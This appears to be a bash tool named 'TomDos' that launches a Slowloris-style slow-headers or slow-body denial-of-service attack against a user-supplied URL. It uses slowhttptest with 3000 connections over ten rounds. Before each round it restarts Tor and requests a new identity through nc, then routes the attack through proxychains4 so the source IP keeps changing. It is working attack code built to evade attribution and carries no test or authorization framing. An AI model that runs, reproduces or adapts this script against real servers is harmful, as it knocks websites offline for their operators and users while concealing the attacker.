#!/bin/bash

# Generate timestamp with desired format
TIMESTAMP=$(date +"%Y_%m_%d-%I:%M:%S_%p")

# Define log folder and file
LOG_DIR="/root/selftoolslogs/TomDos"
mkdir -p "$LOG_DIR"   # Create directory if missing

LOG_FILE="$LOG_DIR/TomDos-log_$TIMESTAMP.txt"

# Define log file with timestamp
echo "===== TomDos Attack Log Started at $(date '+%Y_%m_%d | %I:%M:%S_%p') =====" > "$LOG_FILE"

# Prompt header of TomDos
echo "==========================================================="
echo ""
echo "     ###### #####   #### ###  ######   #####   #####       "
echo "       ##  ##   ## ##  ##  ## ##   ## ##   ## ##           "
echo "       ##  ##   ## ##  ##  ## ## >>>>>>>>> ##  ####        "
echo "       ##  ##   ## ##  ##  ## ##   ## ##   ##     ##       "
echo "       ##   #####  ##  ##  ## ######   ##### #####         "
echo ""
echo "==========================================================="
echo ""

# Prompt for the target URL
read -p "Enter target URL : " TARGET
echo ""

# Validate target URL format
if [[ ! $TARGET =~ ^https?:// ]]; then
    echo "[X] Invalid URL format. Please include http:// or https://"
    exit 1
else
    echo "[*] Valid URL Format Entered : $TARGET" >> "$LOG_FILE"
fi

# Prompt for attack type
echo "Choose attack type:"
echo "  1) Slow Headers (-H) aka Slowloris"
echo "  2) Slow Body (-B)"
read -p "Enter 1 or 2: " ATTACK_OPTION
echo ""

# Decide test type based on input
if [ "$ATTACK_OPTION" == "1" ]; then
    ATTACK_FLAG="-H"
    ATTACK_TYPE="GET"
    echo "[*] Selected attack type: Slow Headers (-H)" >> "$LOG_FILE"
elif [ "$ATTACK_OPTION" == "2" ]; then
    ATTACK_FLAG="-B"
    ATTACK_TYPE="POST"
    echo "[*] Selected attack type: Slow Body (-B)" >> "$LOG_FILE"
else
    echo "[X] Invalid option. Exiting."
    echo "[X] Invalid attack type entered: $ATTACK_OPTION"
    exit 1
fi

# Other configurations
ROUNDS=10
CONNECTIONS=3000
INTERVAL=10
RATE=200

# Start attack loop
for i in $(seq 1 $ROUNDS); do
    echo "==========================================================="
    echo ""
   
    echo -e "[+] [$(date '+%Y_%m_%d | %I:%M:%S_%p')] [Round $i] Restarting Tor service...\n" | tee -a "$LOG_FILE"
    sudo systemctl restart tor >> "$LOG_FILE" 2>&1
    sudo systemctl status tor 2>&1 | tee -a "$LOG_FILE"
    sudo service tor reload >> "$LOG_FILE" 2>&1
    sleep 5

    echo ""
    echo "[+] [$(date '+%Y_%m_%d | %I:%M:%S_%p')] [Round $i] Requesting new Tor identity..." | tee -a "$LOG_FILE"
    echo -e "[+] [$(date '+%Y_%m_%d | %I:%M:%S_%p')] [Round $i] Sending SIGNAL NEWNYM to Tor...\n" | tee -a "$LOG_FILE"
    (
      echo "AUTHENTICATE \"tomdos\""
      echo "SIGNAL NEWNYM"
      echo "QUIT"
    ) | nc 127.0.0.1 9050 >> "$LOG_FILE" 2>&1 
    sleep 5

   IP=""

   # Can use echo -e and put /n inside bouble quote to get new blank line also
   # -e refers that echo will interpret escape sequence like /n /t
   
   if IP=$(proxychains4 curl -s https://checkip.amazonaws.com) && [[ ! $IP =~ "<html>" ]]; then
  	echo -e "\n[✓] [Round $i] Got IP from checkip.amazonaws.com : $IP" | tee -a "$LOG_FILE"
   elif IP=$(proxychains4 curl -s https://icanhazip.com) && [[ ! $IP =~ "<html>" ]]; then
  	echo -e "\n[✓] [Round $i] Got IP from icanhazip.com : $IP" | tee -a "$LOG_FILE"
   elif IP=$(proxychains4 curl -s https://ifconfig.me) && [[ ! $IP =~ "<html>" ]]; then
  	echo -e "\n[✓] [Round $i] Got IP from ifconfig.me : $IP" | tee -a "$LOG_FILE"
   else
  	echo -e "\n[X] [Round $i] Skipped due to IP retrieval failure" | tee -a "$LOG_FILE"
    	IP="N/A"
	continue #skip current loop and start next round
   fi

   echo -e "\n[+] [$(date '+%Y_%m_%d | %I:%M:%S_%p')] [Round $i] Starting slowhttptest at $ATTACK_FLAG on $TARGET..." | tee -a "$LOG_FILE"
   proxychains4 slowhttptest -c $CONNECTIONS $ATTACK_FLAG -g -i $INTERVAL -t $ATTACK_TYPE -r $RATE -u "$TARGET" -x 24 -p 3 -l 300 >> "$LOG_FILE" 2>&1
   
   echo -e "\n[✓] [$(date '+%Y_%m_%d | %I:%M:%S_%p')] Done and Waiting 10s before next round..." | tee -a "$LOG_FILE" 
   sleep 10
done

echo -e "\n[✓] All simulated slowhttptest zombies rounds completed." | tee -a "$LOG_FILE"
echo "===== TomDos Finished at $(date '+%Y_%m_%d | %I:%M:%S_%p') =====" | tee -a "$LOG_FILE"
echo "---------- File name already been saved as $LOG_FILE -----------" | tee -a "$LOG_FILE"

